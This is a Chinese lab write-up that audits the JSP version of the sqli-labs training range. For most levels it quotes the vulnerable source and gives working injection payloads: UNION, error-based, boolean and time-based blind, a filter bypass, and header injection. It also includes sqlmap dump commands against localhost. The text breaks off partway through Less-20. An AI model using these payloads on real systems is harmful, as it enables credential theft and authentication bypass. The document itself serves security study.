# SQL 注入靶场代码审计实战（Less-1 ~ Less-23）

[TOC]

---





这个其实就是**2-mybatis中的一些SQL注入.md**最后一个项目**sqlilab-Jsp-master**，不过当时只是看源码，这次是打靶场



## 先看底层：23 关共用的数据库操作类

读 JSP 之前，先读 `db/SqlConnection.java`。因为 23 个关卡最终都调用它来执行 SQL：

![image-20261202133936294](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202133936294.png)

```java
// db/SqlConnection.java
public ResultSet select(String sql) throws SQLException {
    con = myConnection();
    if (con != null) {
        stmt = con.createStatement();      // ← 用 Statement
        rs = stmt.executeQuery(sql);       // ← 直接执行传进来的字符串
    }
    return rs;
}
```

**漏洞根源就在这里**：底层用 `Statement` 执行完整的 SQL 字符串，没有预编译、没有参数绑定。上层 JSP 只要把用户输入拼进 SQL，输入就一定会变成 SQL 语法的一部分。

后面 23 关，本质上都是在这句话的基础上套不同的“外壳”：变量怎么传进来、用什么符号包、结果怎么带出来。先记住这一点，后面就会轻松很多。

### （1）统一的环境信息（实测得出）

后面所有 payload 用到的库名、表名、字段都是实测的，先列在这里：

| 项目 | 实测结果 |
|---|---|
| 数据库名 | `security` |
| 表名 | `emails`、`referers`、`uagents`、`users` |
| users 表字段 | `id`、`username`、`password` |
| 账号数据 | 8 组：`Dumb:Dumb`、`Angelina:I-kill-you`、`Dummy:p@ssword`、`secure:crappy`、`stupid:stupidity`、`superman:genious`、`batman:mob!le`、`admin:admin` |

![image-20261202134226253](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202134226253.png)

![image-20261202134249658](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202134249658.png)



---

## Less-1 单引号字符型（基础关）

### （1）源码与漏洞点

```jsp
String id = request.getParameter("id");                                    // ① 取参数，无过滤
String sql ="SELECT * FROM users WHERE id='" + id + "' LIMIT 0,1";         // ② 拼进单引号
rs = con.select(sql);                                                      // ③ Statement 执行
```

- **漏洞点**：第 ② 行，`id` 被单引号包着拼进 SQL。输入 `1'` 就能闭合引号，使 `'` 后面的内容逃逸成 SQL 命令。
- 第 ③ 行调用底层 `Statement`，把拼好的字符串原样执行。

### （2）漏洞原理

用户输入的本意是“数据”，但拼接让它变成了“命令”。输入 `1' OR '1'='1`，SQL 变成：

```sql
SELECT * FROM users WHERE id='1' OR '1'='1' LIMIT 0,1
```

`OR '1'='1'` 恒真，条件被绕过。

### （3）漏洞产生流程

1. 输入 `1'` → 引号不配对 → MySQL 报错 → 页面回显报错信息；
2. 从报错确认是单引号字符型；
3. `order by` 数字段 → 3 列；
4. `union select` 找回显位 → 第 2、3 列显示；
5. 把第 2、3 列换成想查的内容，逐条爆出库、表、列、数据。

### （4）Payload

```text
# 判断注入
?id=1'

# 判断列数
?id=1' order by 3--+
?id=1' order by 4--+          → 报错，确定 3 列

# 找回显位
?id=-1' union select 1,2,3--+

# 爆数据库名
?id=-1' union select 1,database(),version()--+

# 爆表名
?id=-1' union select 1,convert(group_concat(table_name) using gbk),3 from information_schema.tables where table_schema=database()--+

# 爆列名
?id=-1' union select 1,convert(group_concat(column_name) using gbk),3 from information_schema.columns where table_schema=database() and table_name='users'--+

# 爆数据
?id=-1' union select 1,convert(group_concat(concat(username,0x3a,password)) using gbk),3 from users--+
```

![image-20261202143242288](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202143242288.png)

---

## Less-2 整型注入（同 Less-1，差异：无引号包裹，不需要闭合）

关键源码只有一行变化：

```jsp
String sql ="SELECT * FROM users WHERE id=" + id + " LIMIT 0,1";    // ← 无引号
```

`id` 两侧没有引号，输入直接是 SQL 的一部分，不需要闭合引号。原理和流程完全同 Less-1，只是 payload 里去掉 `'` 和闭合符。判断类型时输入 `1'` 会报数字附近的语法错，据此确认是整型。

Payload

```text
?id=1'
?id=1 OR 1=1--+
?id=1 order by 4--+                      → 报错，3 列
?id=-1 union select 1,2,3--+
?id=-1 union select 1,database(),3--+
?id=-1 union select 1,convert(group_concat(table_name) using gbk),3 from information_schema.tables where table_schema=database()--+
?id=-1 union select 1,convert(group_concat(column_name) using gbk),3 from information_schema.columns where table_schema=database() and table_name='users'--+
?id=-1 union select 1,convert(group_concat(concat(username,0x3a,password)) using gbk),3 from users--+
```

---

## Less-3 单引号括号变形（同 Less-1，差异：闭合从 `'` 变成 `')`）

```jsp
String sql ="SELECT * FROM users WHERE id=('" + id + "') LIMIT 0,1";    // ← 多了一层括号
```

`id` 被包在 `('...')` 里，闭合时要同时闭合单引号和右括号。原始 SQL 为 `id=('1')`，输入 `1')` 把 `('` 和 `'` 一起闭合，剩余部分用 `--+` 注释掉。判断闭合时输入 `1'` 会报 `near '''') LIMIT...`，报错里多出来的 `)` 就是线索。其余原理、流程同 Less-1。

Payload

```text
?id=1'
?id=1') OR ('1'='1--+
?id=1') order by 4--+                → 报错，3 列
?id=-1') union select 1,2,3--+
?id=-1') union select 1,database(),3--+
?id=-1') union select 1,convert(group_concat(table_name) using gbk),3 from information_schema.tables where table_schema=database()--+
?id=-1') union select 1,convert(group_concat(column_name) using gbk),3 from information_schema.columns where table_schema=database() and table_name='users'--+
?id=-1') union select 1,convert(group_concat(concat(username,0x3a,password)) using gbk),3 from users--+
```

---

## Less-4 双引号括号变形（同 Less-1，差异：闭合从 `'` 变成 `")`）

```jsp
id = "\"" + id + "\"";                                              // ① 先给输入套双引号
String sql ="SELECT * FROM users WHERE id=(" + id + ") LIMIT 0,1";    // ② 再放进括号
```

程序自动在输入两侧加 `"`，再放进 `id=(...)`，所以要闭合的是双引号加右括号 `"`)。输入 `1"` 报错里的 `""")` 提示了这一点。原始 SQL 为 `id=("1")`，输入 `1")` 逃逸后拼接 OR 条件。其余原理、流程同 Less-1。

Payload

```text
?id=1"
?id=1") OR ("1"="1--+
?id=1") order by 4--+                → 报错，3 列
?id=-1") union select 1,2,3--+
?id=-1") union select 1,database(),3--+
?id=-1") union select 1,convert(group_concat(table_name) using gbk),3 from information_schema.tables where table_schema=database()--+
?id=-1") union select 1,convert(group_concat(column_name) using gbk),3 from information_schema.columns where table_schema=database() and table_name='users'--+
?id=-1") union select 1,convert(group_concat(concat(username,0x3a,password)) using gbk),3 from users--+
```

---

## Less-5 报错注入（差异：用 `updatexml` 从报错里带数据）

### （1）源码与漏洞点

```jsp
String sql ="SELECT * FROM users WHERE id='" + id + "' LIMIT 0,1";
rs = con.select(sql);
if (rs.next()) { ... }                // 正常回显用户名密码
catch (SQLException e) {
    <%=e.getMessage()%>               // ← 报错信息回显到页面
}
```

源码和 Less-1 几乎一样，但这关的设计意图是**报错注入**——利用 `e.getMessage()` 把数据库错误显示在页面上。本 Java 版仍会正常回显，所以 union 也能用。

### （2）漏洞原理

`updatexml()` 的第二个参数必须是合法 XPath，传入非法内容时，数据库会把该内容连同错误一起抛出。把要查的数据拼进去，就能从报错里读出来。`0x7e` 是 `~`，做分隔符。

### （3）漏洞产生流程

1. 输入 `1'` 报错确认单引号字符型；
2. 用 `updatexml(1,concat(0x7e,database(),0x7e),1)` 制造报错；
3. 页面显示 `XPATH syntax error: '~security~'`，数据就出来了；
4. 把 `database()` 换成子查询，逐条爆表、列、数据。

> 报错注入一次只显示约 32 个字符，数据长就用 `limit` 逐条取。

### （4）Payload

```text
# 判断注入
?id=1'

# 报错注入 - 爆库名
?id=1' and updatexml(1,concat(0x7e,database(),0x7e),1)--+

# 报错注入 - 爆表名
?id=1' and updatexml(1,concat(0x7e,(select convert(group_concat(table_name) using gbk) from information_schema.tables where table_schema=database()),0x7e),1)--+

# 报错注入 - 爆列名
?id=1' and updatexml(1,concat(0x7e,(select convert(group_concat(column_name) using gbk) from information_schema.columns where table_schema=database() and table_name='users'),0x7e),1)--+

# 报错注入 - 爆数据（limit 逐条，避免 32 字符截断）
?id=1' and extractvalue(1,concat(0x7e,(select concat(username,0x3a,password) from users limit 0,1),0x7e))--+
?id=1' and extractvalue(1,concat(0x7e,(select concat(username,0x3a,password) from users limit 7,1),0x7e))--+

# 本 Java 版也能用 union
?id=-1' union select 1,convert(group_concat(concat(username,0x3a,password)) using gbk),3 from users--+
```

![image-20261202145208920](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202145208920.png)

---

## Less-6 源码写错，无法注入

### （1）源码与漏洞点

```jsp
String id = request.getParameter("id");
id = "\"" + "\"";                                                    // ← 把 id 覆盖成两个双引号
String sql ="SELECT * FROM users WHERE id=" + id + " LIMIT 0,1";      // 输入根本没进 SQL
```

这一关要停下来仔细看：第 2 行 `id = "\"" + "\"";` 把刚取到的用户输入直接覆盖掉了，赋值成字符串 `""`。

### （2）漏洞原理（为什么不成立）

原本的设计应该是双引号注入 `id=("输入")`，但代码写错了——`id` 变量在第 2 行被重新赋值，用户传进来的值丢了。最终 SQL 恒为：

```sql
SELECT * FROM users WHERE id="" LIMIT 0,1
```

`id=""` 查不到任何用户，页面也不回显任何东西。输入根本没进 SQL，所以没有注入流程。

### （3）Payload

```text
# 无。这一关在 Java 版源码里注不进去。
# 若按原版 sqli-labs 设计，闭合应为 ") ，但本靶场无法实现。
```

### （4）实测结果（失败）

`id=1`、`id=1'`、`id=1" union select 1,2,3--+` 全部无回显、无报错，确认无法注入。

![image-20261202144905050](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202144905050.png)

---

## Less-7 三层括号（同 Less-1，差异：闭合 `'))` + 报错写死 + 注释用 `%23`）

```jsp
String sql ="SELECT * FROM users WHERE id=(('" + id + "')) LIMIT 0,1";   // ← 三层括号
...
catch (SQLException e) {
    You have an error in your SQL syntax                                  // ← 报错被写死
}
```

`id` 被包在 `(( '...' ))` 里，闭合要用 `'))`；报错信息被替换成固定文字，不再泄露具体错误，但这不影响注入，只是少了报错提示这个辅助手段。

先观察源码发现是三层括号，用 `-1'))` 闭合，后面 union 爆数据同 Less-1。

Payload

```text
# 判断闭合
?id=1') OR ('1'='1--+       → 成功显示 Dumb，确认 ')

# 判断列数
?id=1')) order by 4--+

# 找回显位 + 爆库表列数据
?id=-1')) union select 1,2,3%23
?id=-1')) union select 1,database(),3%23
?id=-1')) union select 1,convert(group_concat(table_name) using gbk),3 from information_schema.tables where table_schema=database()%23
?id=-1')) union select 1,convert(group_concat(column_name) using gbk),3 from information_schema.columns where table_schema=database() and table_name='users'%23
?id=-1')) union select 1,convert(group_concat(concat(username,0x3a,password)) using gbk),3 from users%23
```

![image-20261202145756363](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202145756363.png)

---

## Less-8 布尔盲注（同 Less-1，差异：报错不回显，但实际仍能 union）

```jsp
String sql ="SELECT * FROM users WHERE id='" + id + "' LIMIT 0,1";
...
catch (SQLException e) {
    // 空，不回显报错
}
```

和 Less-1 唯一的源码差异是 catch 块里不回显报错，标题标注为“布尔盲注”。但源码层面仍是单引号字符型拼接，本 Java 版并没有真正实现盲注——实测发现 `union select` 照样能回显数据，所以按 Less-1 的方式打即可。若按盲注思路，则是靠页面“有数据/无数据”判断条件真假，逐字符猜解。

Payload

```text
# 判断注入（布尔盲注思路：真假对比）
?id=1' and '1'='1--+         → 有数据
?id=1' and '1'='2--+         → 无数据

# 本 Java 版实际可直接 union
?id=-1' union select 1,2,3--+
?id=-1' union select 1,database(),3--+
?id=-1' union select 1,convert(group_concat(table_name) using gbk),3 from information_schema.tables where table_schema=database()--+
?id=-1' union select 1,convert(group_concat(column_name) using gbk),3 from information_schema.columns where table_schema=database() and table_name='users'--+
?id=-1' union select 1,convert(group_concat(concat(username,0x3a,password)) using gbk),3 from users--+
```

![image-20261202150037684](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202150037684.png)

---

## Less-9 时间盲注（差异：无回显差异，靠 `sleep()` 延时判断）

### （1）源码与漏洞点

```jsp
String sql ="SELECT * FROM users WHERE id='" + id + "' LIMIT 0,1";
...
if (rs.next()) { You are in........... }
catch (SQLException e) { You are in........... }   // ← 报错时也显示同样内容
```

和 Less-1 的差异：页面只显示 “You are in...........” 这一句，看起来真假一样。但**仔细读源码会发现它其实有真假差异**，这也是这关最值得记的一点：

- 条件为真 → 查到 id=1 这行 → `rs.next()` 为 true → 显示 “You are in...........”
- 条件为假 → 查不到行 → `rs.next()` 为 false → **什么都不显示**（catch 不触发）
- SQL 报错 → 走 catch → 也显示 “You are in...........”

所以只要 payload 语法正确不触发报错，真假就有内容差异：**有 "You are in" vs 空白**，响应长度差 116 字节。这关既能当时间盲注，也能当布尔盲注——布尔比时间快得多。

### （2）漏洞原理

- **时间盲注**：用 `sleep()` 制造时间差，条件成立延时 3 秒，不成立立即返回。
- **布尔盲注**：靠 “You are in” 出现与否判断条件真假，看响应长度即可，不用等。

### （3）漏洞产生流程

1. 输入 `1' and sleep(3)--+`，实测耗时 3 秒 → 确认单引号注入；
2. 时间盲注用 `if(条件,sleep(3),0)`，布尔盲注用 `and 条件`，二选一；
3. 逐字符猜出完整库名、表名、数据。

### （4）Payload 方法一：布尔盲注 + Burp Intruder 的 Length 列（推荐）

不用 sleep，看响应长度 —— 599 字节是猜对，483 字节是猜错。

```text
# 先确认真假有长度差异
?id=1' and 1=1--+                    → 599 字节（真）
?id=1' and 1=2--+                    → 483 字节（假）

# 猜库名第 1 个字符（把 ASCII 值设为 payload 位置）
?id=1' and ascii(substr(database(),1,1))=97--+


# 猜表名
?id=1' and ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1))=97--+

# 猜数据
?id=1' and ascii(substr((select username from users limit 0,1),1,1))=97--+
```

**这个逻辑上应该可行，但是我复现失败了。**

### （5）Payload 方法二：sqlmap 自动化

sqlmap 的布尔检测会被这关的“报错页也显示 You are in”搞混，判定为假阳性；**要指定时间盲注技术** `--technique=T`，实测能跑通。

```bash
# 爆库名（--batch 自动确认，--dbms 避免误判成 CrateDB，--time-sec 设延时）
python sqlmap.py -u "http://localhost/sqlilabs_war/less9.jsp?id=1" --batch --dbms=mysql --technique=T --time-sec=3 --current-db
# → current database: 'security'

# 爆表名
python sqlmap.py -u "http://localhost/sqlilabs_war/less9.jsp?id=1" --batch --dbms=mysql --technique=T --time-sec=2 -D security --tables
# → emails, referers, uagents, users

# 爆字段
python sqlmap.py -u "http://localhost/sqlilabs_war/less9.jsp?id=1" --batch --dbms=mysql --technique=T --time-sec=2 -D security -T users --columns

# 爆数据
python sqlmap.py -u "http://localhost/sqlilabs_war/less9.jsp?id=1" --batch --dbms=mysql --technique=T --time-sec=2 -D security -T users --dump
```

sqlmap 会自动优化延时（实测把 3 秒调到 1 秒），所以比手工快。三个坑要记住：**必须加 `--dbms=mysql`**（否则误判）、**必须加 `--technique=T`**（否则假阳性）、`--batch` 让它不弹交互确认。

![image-20261202161316540](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202161316540.png)

### （6）Payload 方法三：手工时间盲注（理解原理用）

```text
?id=1' and sleep(3)--+                    → 耗时约 3 秒

?id=1' and if(ascii(substr(database(),1,1))=115,sleep(3),0)--+   → s，延时
?id=1' and if(ascii(substr(database(),1,1))=97,sleep(3),0)--+    → a，不延时
?id=1' and if(ascii(substr(database(),2,1))=101,sleep(3),0)--+   → e，延时

?id=1' and if(ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1))=101,sleep(3),0)--+
?id=1' and if(ascii(substr((select username from users limit 0,1),1,1))=68,sleep(3),0)--+
```

Burp 若要用时间盲注：结果表右键勾选 **Time**（或 Response completed）列，跑完按时间排序；同时把并发线程设为 1，否则多个请求并行会互相干扰延时判断。

---

## Less-10 时间盲注（同 Less-9，差异：闭合从 `'` 变成 `"`）

```jsp
String sql ="SELECT * FROM users WHERE id=\"" + id + "\" LIMIT 0,1";   // ← 双引号
```

只有闭合符从 `'` 换成 `"` 这一处不同，其余原理、流程完全同 Less-9，靠 `sleep()` 延时判断。

Payload（注意：这关是双引号闭合，必须加 `--level=2`，否则 sqlmap 默认只测单引号和括号，会误判为不可注入）

```bash
# 爆数据库名
python sqlmap.py -u "http://localhost/sqlilabs_war/less10.jsp?id=1" --batch --dbms=mysql --technique=T --time-sec=3 --level=2 --current-db

# 爆表名
python sqlmap.py -u "http://localhost/sqlilabs_war/less10.jsp?id=1" --batch --dbms=mysql --technique=T --time-sec=3 --level=2 -D security --tables

# 爆列名
python sqlmap.py -u "http://localhost/sqlilabs_war/less10.jsp?id=1" --batch --dbms=mysql --technique=T --time-sec=3 --level=2 -D security -T users --columns

# 爆数据
python sqlmap.py -u "http://localhost/sqlilabs_war/less10.jsp?id=1" --batch --dbms=mysql --technique=T --time-sec=3 --level=2 -D security -T users --dump
```

![image-20261202163221902](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202163221902.png)

---

## Less-11 POST 单引号字符型（差异：参数从 GET 换到 POST，有两个注入点）

### （1）源码与漏洞点

```jsp
if(request.getMethod().equals("POST")) {
    String uname = request.getParameter("uname");
    String passwd = request.getParameter("passwd");
    String sql ="SELECT username, password FROM users WHERE username='" + uname + "' and password='" + passwd + "' LIMIT 0,1";   // ← 两个参数都拼接
```

和 Less-1 的差异：参数从 GET 的 `id` 变成 POST 的 `uname` / `passwd`；有两个注入点，且 SQL 里有 `and password=...`，要注释掉后半段才能绕过；成功显示 flag.jpg，失败显示 slap.jpg。

### （2）漏洞原理

同 Less-1。`uname` 输入 `admin' OR '1'='1` 后，`and password=...` 被注释掉，恒真登录。

### （3）漏洞产生流程

1. POST 提交 `uname=admin' OR '1'='1-- ` 绕过登录；
2. 用 `union select` 把回显位换成想查的数据；
3. 结果从 `Your Login name` / `Your Password` 两处显示。

### （4）Payload

```text
# 判断注入（POST）
uname=admin' OR '1'='1-- &passwd=x

# 判断列数
uname=admin' order by 2-- &passwd=x

# 爆数据库名（第 2 列回显到 Password 位置）
uname=-1' union select 1,database()-- &passwd=x

# 爆表名
uname=-1' union select 1,convert(group_concat(table_name) using gbk) from information_schema.tables where table_schema=database()-- &passwd=x

# 爆列名
uname=-1' union select 1,convert(group_concat(column_name) using gbk) from information_schema.columns where table_schema=database() and table_name='users'-- &passwd=x

# 爆数据（一次全出：concat 用冒号连接账号密码，group_concat 合并成一行）
uname=-1' union select 1,group_concat(concat(username,0x3a,password)) from users-- &passwd=x
```

![image-20261202164907003](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202164907003.png)

---

## Less-12 POST 双引号括号（同 Less-11，差异：闭合从 `'` 变成 `")`）

```jsp
String sql ="SELECT username, password FROM users WHERE username=(\"" + uname +
            "\") and password=(\"" + passwd + "\") LIMIT 0,1";
```

只有闭合符从 `'` 变成 `")`，其余原理、流程、回显方式同 Less-11。

### （1）Payload

```text
uname=admin") OR ("1"="1-- &passwd=x

# 爆数据库名（SQL 只有 2 列，union 也必须 2 列）
uname=-1") union select 1,database()-- &passwd=x

# 爆表名
uname=-1") union select 1,convert(group_concat(table_name) using gbk) from information_schema.tables where table_schema=database()-- &passwd=x

# 爆列名
uname=-1") union select 1,convert(group_concat(column_name) using gbk) from information_schema.columns where table_schema=database() and table_name='users'-- &passwd=x

# 爆数据（一次全出）
uname=-1") union select 1,group_concat(concat(username,0x3a,password)) from users-- &passwd=x
```

![image-20261202165323353](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202165323353.png)

---

## Less-13 POST 单引号括号（同 Less-11，差异：闭合 `')` + 回显被注释，改用报错注入）

```jsp
String sql ="SELECT username, password FROM users WHERE username=('" + uname +
            "') and password=('" + passwd + "') LIMIT 0,1";
...
<%--Your Login name:<%=rs.getString("username")%></br>--%>    // ← 回显被注释掉
```

闭合符是 `')`；用户名密码的回显被 JSP 注释 `<%-- --%>` 掉了，只能靠图片判断成败。注入点和 `and password` 的绕过方式同 Less-11。因为回显没了，改用报错注入带数据——本关 catch 里还保留 `e.getMessage()`，正好可用。

### （1）Payload（sqlmap 自动化。报错注入一次只显示约 32 字符，手工爆数据要逐条翻页，用 sqlmap 一次 dump 全部）

```bash
# 爆数据库名
python sqlmap.py -u "http://localhost/sqlilabs_war/less13.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --current-db

# 爆表名
python sqlmap.py -u "http://localhost/sqlilabs_war/less13.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql -D security --tables

# 爆列名
python sqlmap.py -u "http://localhost/sqlilabs_war/less13.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql -D security -T users --columns

# 爆数据（一次导出全部账号密码）
python sqlmap.py -u "http://localhost/sqlilabs_war/less13.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql -D security -T users --dump
```

![image-20261202164947330](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202164947330.png)

---

## Less-14 POST 双引号（同 Less-13，差异：闭合从 `')` 变成 `"`）

```jsp
String sql ="SELECT username, password FROM users WHERE username=\"" + uname +
            "\" and password=\"" + passwd + "\" LIMIT 0,1";
<%--回显被注释--%>
```

只有闭合符从 `')` 变成 `"`（只有双引号，无括号），其余原理、流程同 Less-13，同样靠报错注入带数据。

### （1）Payload（sqlmap 自动化，同 Less-13，只是闭合符是 `"`）

```bash
# 爆数据库名
python sqlmap.py -u "http://localhost/sqlilabs_war/less14.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --current-db

# 爆表名
python sqlmap.py -u "http://localhost/sqlilabs_war/less14.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql -D security --tables

# 爆列名
python sqlmap.py -u "http://localhost/sqlilabs_war/less14.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql -D security -T users --columns

# 爆数据（一次导出全部账号密码）
python sqlmap.py -u "http://localhost/sqlilabs_war/less14.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql -D security -T users --dump
```

---

## Less-15 POST 单引号盲注（同 Less-9，差异：参数在 POST，靠图片真假判断）

```jsp
String sql ="SELECT username, password FROM users WHERE username='" + uname +
            "' and password='" + passwd + "' LIMIT 0,1";
<%--回显和报错都被注释，完全无回显--%>
<%--<%=e.getMessage()%>--%>
```

和 Less-13 的差异：连报错信息也注释掉了，页面只剩 flag.jpg / slap.jpg，是真正的盲注。思路同 Less-9：单引号字符型拼接，靠响应时间或图片真假判断条件，用 `sleep()` 逐个字符猜。

### （1）Payload

```bash
# 爆数据库名
python sqlmap.py -u "http://localhost/sqlilabs_war/less15.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --technique=T --time-sec=3 --current-db

# 爆表名
python sqlmap.py -u "http://localhost/sqlilabs_war/less15.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --technique=T --time-sec=3 -D security --tables

# 爆列名
python sqlmap.py -u "http://localhost/sqlilabs_war/less15.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --technique=T --time-sec=3 -D security -T users --columns

# 爆数据
python sqlmap.py -u "http://localhost/sqlilabs_war/less15.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --technique=T --time-sec=3 -D security -T users --dump
```

---

## Less-16 POST 双引号括号盲注（同 Less-15，差异：闭合 `")`）

```jsp
String sql ="SELECT username, password FROM users WHERE username=(\"" + uname +
            "\") and password=(\"" + passwd + "\") LIMIT 0,1";
<%--回显和报错都注释--%>
```

只有闭合符从 `'` 变成 `")`，其余原理、流程同 Less-15。

### （1）Payload（同 Less-15，差异：闭合是 `")` 双引号，要加 `--level=2`）

```bash
# 爆数据库名
python sqlmap.py -u "http://localhost/sqlilabs_war/less16.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --technique=T --time-sec=3 --level=2 --current-db

# 爆表名
python sqlmap.py -u "http://localhost/sqlilabs_war/less16.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --technique=T --time-sec=3 --level=2 -D security --tables

# 爆列名
python sqlmap.py -u "http://localhost/sqlilabs_war/less16.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --technique=T --time-sec=3 --level=2 -D security -T users --columns

# 爆数据
python sqlmap.py -u "http://localhost/sqlilabs_war/less16.jsp" --data="uname=admin&passwd=admin" -p uname --batch --dbms=mysql --technique=T --time-sec=3 --level=2 -D security -T users --dump
```

---

## Less-17 带 check_input 过滤的 UPDATE 注入（差异：第一次出现过滤函数）

### （1）源码与漏洞点

```jsp
uname = Tools.check_input(uname,15);                                        // ← 过滤 uname
String sql ="SELECT username, password FROM users WHERE username=" + uname + " LIMIT 0,1";
...
String update = "UPDATE users SET password = '" + passwd + "' WHERE username='" +uname + "'";   // ← passwd 直接拼接
```

前 16 关都没有任何过滤，这关第一次出现 `Tools.check_input()`，只过滤 `uname`；`passwd` 没过滤但进了 UPDATE 语句。

### （2）漏洞原理

先看 `Tools.check_input()` 做了什么：

```java
public static String check_input(String value, int len) {
    if ((value != null || value.equals("")) && value.length() > 15) {
        value = value.substring(0, len);          // ① 截断到 15 字符
    }
    if (!isInteger(value)) {
        value = "'" + StringEscapeUtils.escapeSql(value) + "'";   // ② 非数字就转义引号
    } else {
        value = value.replaceAll("[^0-9]", "");    // ③ 数字就只留数字
    }
    return value;
}
```

- 输入的单引号会被 `escapeSql()` 转义成 `''`，常规闭合失效；
- 而且长度被截到 15 字符，payload 不能太长；
- **绕过办法**：用反斜杠 `\` 让转义“自我抵消”。输入 `1\' or 1=1#`，`escapeSql` 把 `'` 变成 `''`，但前面的 `\` 会让第一个 `'` 被当作转义符，结果 SQL 里的引号配对被改变，条件逃逸成功。

### （3）漏洞产生流程

1. 常规 `admin' OR 1=1-- ` 登录失败（slap1.jpg）；
2. 改用 `1\' or 1=1#` 绕过 → 显示 flag1.jpg；
3. 本关还有 UPDATE 注入面（`passwd` 未过滤），可进一步利用。

### （4）Payload

```text
# 常规注入（失败，被转义）
uname=admin' OR 1=1-- &passwd=x                    → slap1.jpg

# 反斜杠绕过（成功）
uname=1\' or 1=1#&passwd=x                         → flag1.jpg

# 绕过 + UPDATE 注入（passwd 位置未过滤）
uname=1\' or 1=1#&passwd=x' where username='Dumb'#
```

![image-20261202173936841](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202173936841.png)

![image-20261202174007127](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202174007127.png)



---

## Less-18 带 check_input 的 INSERT（同 Less-17，差异：注入点换成 User-Agent 头）

```jsp
uname = Tools.check_input(uname,20);
passwd = Tools.check_input(passwd,20);
String sql ="SELECT users.username, users.password FROM users WHERE users.username=" + uname +
            "and users.password=" + passwd + " ORDER BY users.id DESC LIMIT 0,1";
...
String insert="INSERT INTO uagents(uagent, ip_address, username) VALUES ('" + uagent + "', '" + ip + "', " + uname + ")";   // ← uagent 未过滤
```

过滤长度变成 20，`check_input` 逻辑和绕过方式同 Less-17。新东西是登录成功后把 User-Agent 头拼进 INSERT 语句，`uagent` 没过滤，是另一个注入点。先用 `1\' or 1=1#` 绕过登录过滤，再在 HTTP 头里注入。

### （1）Payload

这关的注入点在 **User-Agent 头**,不是登录框。登录要用真实账号密码(本靶场是 `admin` / `test`),不用绕过滤。注意 INSERT 语句里 `uagent` 被单引号包着,后面还有 `, ip, uname)` 要配对——**不能用 `#` 或 `--+` 注释**(会把右括号一起注释掉,导致语法错),要用 `and '1'='1` 把引号补回来。

```text
# 第一步：用真实账号登录（POST）
uname=admin&passwd=test

# 第二步：User-Agent 头注入 - 爆库名
User-Agent: 1' and updatexml(1,concat(0x7e,database(),0x7e),1) and '1'='1


# 爆表名
User-Agent: 1' and updatexml(1,concat(0x7e,(select convert(group_concat(table_name) using gbk) from information_schema.tables where table_schema=database()),0x7e),1) and '1'='1


# 爆数据（报错一次只显示约 32 字符，用 limit 逐条；账号密码用 concat 拼接）
User-Agent: 1' and updatexml(1,concat(0x7e,(select concat(username,0x3a,password) from users limit 0,1),0x7e),1) and '1'='1

```

![image-20261202175814784](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202175814784.png)

![image-20261202175850912](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261202175850912.png)



---

## Less-19 带 check_input 的 INSERT（同 Less-18，差异：注入点换成 Referer 头）

```jsp
uname = Tools.check_input(uname,20);
passwd = Tools.check_input(passwd,20);
String insert="INSERT INTO referers(referer, ip_address) VALUES ('" + uagent + "', '" + ip + "')";   // ← referer 未过滤
```

把 User-Agent 换成了 Referer 头，注入点位置变了，原理、流程、绕过方式都同 Less-18。

### （1）Payload

同 Less-18：用真实账号 `admin` / `test` 登录,注入点在 **Referer 头**,闭合必须用 `and '1'='1`(不能用 `#` 注释,会破坏 INSERT 的括号)。

```text
# 第一步：登录
uname=admin&passwd=test

# Referer 头注入 - 爆库名
Referer: 1' and updatexml(1,concat(0x7e,database(),0x7e),1) and '1'='1


# 爆表名
Referer: 1' and updatexml(1,concat(0x7e,(select convert(group_concat(table_name) using gbk) from information_schema.tables where table_schema=database()),0x7e),1) and '1'='1

# 爆数据（limit 逐条）
Referer: 1' and updatexml(1,concat(0x7e,(select concat(username,0x3a,password) from users limit 0,1),0x7e),1) and '1'='1
```

---

## Less-20 Cookie 注入（差异：注入点从参数换成 Cookie）

### （1）源码与漏洞点

```jsp
// POST 登录分支
uname = Tools.check_input(uname,20);
String sql ="SELECT username, password FROM users WHERE username=" + uname + " and password=" + passwd + " ORDER BY id DESC LIMIT 0,1";
cookie = new Cookie("uname", rs.getString("username"));       // ← 登录后把用户名写进 Cookie

// 非 POST 分支（已登录状态）
String sql1 = "SELECT * FROM users WHERE username='" + cookie.getValue() + "' LIMIT 0,1";   // ← Cookie 直接拼进 SQL
```

